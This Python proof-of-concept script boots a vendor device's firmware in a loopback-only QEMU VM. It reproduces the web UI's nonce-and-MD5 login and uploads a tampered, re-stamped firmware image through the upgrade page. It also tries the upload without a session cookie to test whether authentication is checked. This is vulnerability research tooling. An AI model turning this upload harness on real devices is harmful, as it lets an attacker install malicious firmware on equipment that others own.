"""B15-17 full-system PoC driver: boot the vendor firmware userspace (XGUI on TCP 80) in one QEMU VM,
log in to the vendor web UI the way logon.htm does, and upload a crafted '.z' through the vendor
upgrade page (/upgrade.htm, multipart part "System").  Everything is recorded under --out.

usage: python3 -I vm_poc.py --cpio <virt.cpio.gz> --dtb <simplefb.dtb> --img <dir with t*.z> --out <dir>
                      [--user admin --password admin] [--no-login]

Host ports are bound to 127.0.0.1 only and live as long as this VM.  Nothing but the loopback
address is ever contacted.  The VM is terminated in a finally block.
"""
import hashlib, http.client, json, os, re, shlex, signal, socket, subprocess as sp, sys, time
from pathlib import Path

ap = sys.argv[1:]
def opt(name, default=None):
    return ap[ap.index(name) + 1] if name in ap else default
cpio = Path(opt('--cpio')).resolve(); dtb = Path(opt('--dtb')).resolve()
img = Path(opt('--img')).resolve(); out = Path(opt('--out')).resolve(); out.mkdir(parents=True, exist_ok=True)
user, password = opt('--user', 'admin'), opt('--password', 'admin')
do_login = '--no-login' not in ap
kernel = Path.home() / 'datasets/kernels/arm_virt/vmlinuz-6.1.0-50-armmp'
GUEST_IP = '192.168.1.15'
TAG = 'B15-17-poc'

def allocate():
    with socket.socket() as s:
        s.bind(('127.0.0.1', 0)); return s.getsockname()[1]
port = allocate()
net = ('user,id=n0,restrict=on,ipv6=off,net=192.168.1.0/24,host=192.168.1.2,dhcpstart=%s,'
       'hostfwd=tcp:127.0.0.1:%d-%s:80' % (GUEST_IP, port, GUEST_IP))
cmd = ['qemu-system-arm', '-name', TAG, '-M', 'virt,highmem=off', '-cpu', 'cortex-a15', '-m', '512',
       '-accel', 'tcg', '-no-reboot', '-display', 'none', '-monitor', 'none', '-serial', 'stdio',
       '-kernel', str(kernel), '-initrd', str(cpio), '-dtb', str(dtb),
       '-append', 'console=ttyAMA0,115200 rdinit=/init panic=1',
       '-netdev', net, '-device', 'virtio-net-device,netdev=n0', '-device', 'virtio-rng-device']
(out / 'argv.txt').write_text(shlex.join(cmd) + '\n')
summary = {'tag': TAG, 'host_port': port, 'qemu': shlex.join(cmd), 'steps': []}
def say(*a): print(*a, flush=True)
def interrupted(*_): raise InterruptedError()
signal.signal(signal.SIGHUP, interrupted); signal.signal(signal.SIGTERM, interrupted)

class Serial:
    def __init__(self, proc):
        self.proc, self.buf, self.pos = proc, b'', 0
        import threading
        self.lock = threading.Lock()
        def reader():
            while True:
                b = proc.stdout.read1(65536)
                if not b: return
                with self.lock: self.buf += b
        threading.Thread(target=reader, daemon=True).start()
    def data(self, start=0):
        with self.lock: return self.buf[start:]
    def wait_for(self, marker, seconds, start=0):
        until = time.monotonic() + seconds
        while time.monotonic() < until and proc.poll() is None:
            if marker in self.data(start): return True
            time.sleep(0.25)
        return False
    def send(self, s):
        proc.stdin.write((s + '\n').encode()); proc.stdin.flush()
ser = None
def guest(cmds, label, wait=25):
    """Run shell commands on the vendor serial console (inittab: ::respawn:-/bin/sh)."""
    start = len(ser.data()); time.sleep(0.5)
    b, e = 'BEGIN_%s' % label, 'END_%s' % label
    ser.send('echo %s; %s; echo %s' % (b, '; '.join(cmds), e))
    ok = ser.wait_for((e + '\r').encode(), wait, start)
    time.sleep(1.0)
    data = ser.data(start)
    (out / ('guest_%s.txt' % label)).write_bytes(data)
    m = re.search(re.escape(b) + r'\r?\n(.*?)' + re.escape(e), data.replace(b'\r\r\n', b'\n').decode('latin1'), re.S)
    return ok, (m.group(1) if m else data.decode('latin1'))

def raw_http(method, path, body=b'', headers=(), timeout=240, name=None, version='HTTP/1.0'):
    """Minimal HTTP/1.0 client (XGUI answers HTTP/1.1 requests with a chunked header but an unchunked body)."""
    req = ('%s %s %s\r\nHost: 127.0.0.1\r\nConnection: close\r\n' % (method, path, version)).encode()
    for k, v in headers: req += ('%s: %s\r\n' % (k, v)).encode()
    req += b'\r\n'
    s = socket.create_connection(('127.0.0.1', port), timeout=30); s.settimeout(timeout)
    t0 = time.monotonic(); cstart = len(ser.data()) if ser else 0
    chunks, err = [], None
    try:
        s.sendall(req + body)
        while True:
            b = s.recv(65536)
            if not b: break
            chunks.append(b)
    except (socket.timeout, ConnectionResetError, BrokenPipeError) as e:
        err = repr(e)
        chunks.append(('\n[client: %s]\n' % err).encode())
    s.close()
    data = b''.join(chunks); dt = time.monotonic() - t0
    head, _, resp = data.partition(b'\r\n\r\n')
    if name:
        (out / (name + '.response.bin')).write_bytes(data)
        (out / (name + '.console.txt')).write_bytes(ser.data(cstart) if ser else b'')
        (out / (name + '.request.txt')).write_text(req.decode('latin1') + '[body %d bytes]\n' % len(body))
    status = head.split(b'\r\n')[0].decode('latin1')[:120]
    return dict(status=status, body_bytes=len(resp), seconds=round(dt, 2), head=head.decode('latin1'), body=resp, client_error=err)

def step(d):
    summary['steps'].append(d); say({k: v for k, v in d.items() if k not in ('head', 'body')})
    (out / 'summary.json').write_text(json.dumps(summary, indent=2) + '\n')

def multipart(path, field='System'):
    bnd = '----B15PoCBoundary7f3a9c'
    head = ('--%s\r\nContent-Disposition: form-data; name="%s"; filename="firmware.z"\r\n'
            'Content-Type: application/octet-stream\r\n\r\n' % (bnd, field)).encode()
    return bnd.encode(), head + path.read_bytes() + ('\r\n--%s--\r\n' % bnd).encode()

proc = sp.Popen(cmd, stdin=sp.PIPE, stdout=sp.PIPE, stderr=sp.DEVNULL)
code = 0
try:
    summary['qemu_pid'] = proc.pid
    ser = Serial(proc)
    say('vm pid', proc.pid, 'host port', port)
    t0 = time.monotonic()
    ready = ser.wait_for(b'rc init done', 120)
    summary['rcS_done_s'] = round(time.monotonic() - t0, 1)
    say('rc init done:', ready, 'after', summary['rcS_done_s'], 's')
    # wait until the vendor web server answers (slirp accepts the TCP connect long before that)
    up = None; until = time.monotonic() + 150
    while time.monotonic() < until and proc.poll() is None:
        try:
            r = raw_http('GET', '/', timeout=20)
            if r['status'].startswith('HTTP/1.'): up = r; break
        except OSError:
            pass
        time.sleep(2)
    summary['web_up_s'] = round(time.monotonic() - t0, 1)
    if not up:
        say('vendor web server never answered'); code = 3
    else:
        say('vendor web server up after', summary['web_up_s'], 's:', up['status'])
        guest(['netstat -lntup 2>/dev/null | grep -v "^Active"', 'ps | grep -E "XGUI|callManager"'], 'before')
        jar = {}
        def jar_cookie():
            return ('Cookie', '; '.join('%s=%s' % kv for kv in jar.items())) if jar else None
        def absorb(head):
            for k, v in re.findall(r'Set-Cookie:\s*([^=;\s]+)=([^;\r\n]+)', head, re.I):
                jar[k] = v
        absorb(up['head'])
        step(dict(name='01_get_root_no_cookie', request='GET /', **{k: up[k] for k in ('status', 'body_bytes', 'seconds', 'head', 'client_error')},
                  login_page=b'<title>Login</title>' in up['body'], set_cookie=dict(jar)))
        cookie = None
        if do_login and up['body']:
            # logon.htm: new xAjax("GET", "key==nonce?now=<ms>") -> responseText = nonce; cookie auth=<nonce>
            n, nonce = None, ''
            now = int(time.time() * 1000)
            variants = [('/key==nonce', [], 'HTTP/1.0'),
                        ('/key==nonce?now=%d' % now, [('Referer', 'http://127.0.0.1/'), ('Accept', '*/*')], 'HTTP/1.0'),
                        ('/key==nonce?now=%d' % now, [('Referer', 'http://127.0.0.1/'), ('Accept', '*/*')], 'HTTP/1.1'),
                        ('/key==nonce', [('Referer', 'http://127.0.0.1/logon.htm'), ('Accept', '*/*')], 'HTTP/1.1'),
                        ('/logon.htm/key==nonce?now=%d' % now, [], 'HTTP/1.0'),
                        ('/key==nonce.magicMark?now=%d' % now, [], 'HTTP/1.0')]
            for vi, (vpath, vhdrs, vver) in enumerate(variants):
                n = raw_http('GET', vpath, headers=[h for h in [jar_cookie()] if h] + vhdrs, name='02_get_nonce_v%d' % vi, version=vver)
                absorb(n['head'])
                nonce = n['body'].strip().decode('latin1', 'replace')
                step(dict(name='02_get_nonce_v%d' % vi, request='GET %s %s %s (cookie %s)' % (vpath, vhdrs, vver, jar),
                          **{k: n[k] for k in ('status', 'body_bytes', 'seconds', 'head', 'client_error')}, body_preview=nonce[:120]))
                if n['status'].endswith('200 OK'): break
            if n['status'].endswith('200 OK') and nonce and re.fullmatch(r'[0-9A-Za-z]+', nonce):
                jar['auth'] = nonce                       # document.cookie = "auth=" + nonce (getNonce)
                digest = hashlib.md5(('%s:%s:%s' % (user, password, nonce)).encode()).hexdigest()
                body = ('encoded=%s%%3A%s&CurLanguage=0&ReturnPage=%%2F' % (user, digest)).encode()
                l = raw_http('POST', '/', body, [('Content-Type', 'application/x-www-form-urlencoded'),
                                                 ('Content-Length', str(len(body))), jar_cookie()], name='03_login')
                absorb(l['head'])
                step(dict(name='03_login', request='POST / encoded=%s:md5(%s:%s:%s) (cookie %s)' % (user, user, '*' * len(password), nonce, jar),
                          **{k: l[k] for k in ('status', 'body_bytes', 'seconds', 'head', 'client_error')}, cookie=dict(jar)))
                p = raw_http('GET', '/upgrade.htm', headers=[jar_cookie()], name='04_get_upgrade_page')
                absorb(p['head'])
                logged_in = b'FORM_SOFTWARE' in p['body']
                step(dict(name='04_get_upgrade_page', request='GET /upgrade.htm (cookie %s)' % jar, **{k: p[k] for k in ('status', 'body_bytes', 'seconds', 'head', 'client_error')},
                          has_upgrade_form=logged_in, still_login_page=b'<title>Login</title>' in p['body']))
                if logged_in: cookie = jar_cookie()
                else: cookie = None
            else:
                cookie = None
        for name, image in (('05_upload_t3_tampered_restamped', 't3_tampered_restamped.z'),):
            bnd, body = multipart(img / image)
            hdrs = [('Content-Type', 'multipart/form-data; boundary=' + bnd.decode()), ('Content-Length', str(len(body)))]
            if cookie: hdrs.append(cookie)
            r = raw_http('POST', '/upgrade.htm', body, hdrs, name=name)
            absorb(r['head'])
            step(dict(name=name, request='POST /upgrade.htm multipart part "System" = %s (%d bytes body, sha256 %s)' % (
                      image, len(body), hashlib.sha256(body).hexdigest()), with_cookie=bool(cookie),
                      **{k: r[k] for k in ('status', 'body_bytes', 'seconds', 'head', 'client_error')},
                      body_preview=r['body'][:300].decode('latin1', 'replace')))
            time.sleep(10)
        if cookie:
            # control: the same kind of request without a session cookie
            bnd, body = multipart(img / 't1_vendor.z')
            r = raw_http('POST', '/upgrade.htm', body, [('Content-Type', 'multipart/form-data; boundary=' + bnd.decode()),
                                                        ('Content-Length', str(len(body)))], name='06_upload_no_cookie')
            step(dict(name='06_upload_t1_vendor_no_cookie', request='POST /upgrade.htm (no cookie)', with_cookie=False,
                      **{k: r[k] for k in ('status', 'body_bytes', 'seconds', 'head', 'client_error')},
                      body_preview=r['body'][:300].decode('latin1', 'replace')))
        time.sleep(5)
        if proc.poll() is None:
            ok, txt = guest(['ls -la /userdata | grep -i -E "upgraded|poc_"', 'cat /userdata/upgraded 2>/dev/null; echo "(cat rc=$?)"',
                             'ps | grep -E "XGUI|callManager"', 'uptime'], 'after')
            say('guest after:', txt.strip()[:600])
        else:
            say('QEMU exited during the run (guest rebooted?) rc =', proc.returncode)
except InterruptedError:
    code = 9
except Exception as e:  # keep going to the cleanup, record the failure
    code = 8; summary['error'] = repr(e); say('ERROR', repr(e))
finally:
    if ser: (out / 'console.log').write_bytes(ser.data())
    if proc.poll() is None:
        proc.terminate()
        try: proc.wait(timeout=10)
        except sp.TimeoutExpired: proc.kill(); proc.wait()
    summary['qemu_exit'] = proc.returncode
    (out / 'summary.json').write_text(json.dumps(summary, indent=2) + '\n')
    say('QEMU exit', proc.returncode)
sys.exit(code)
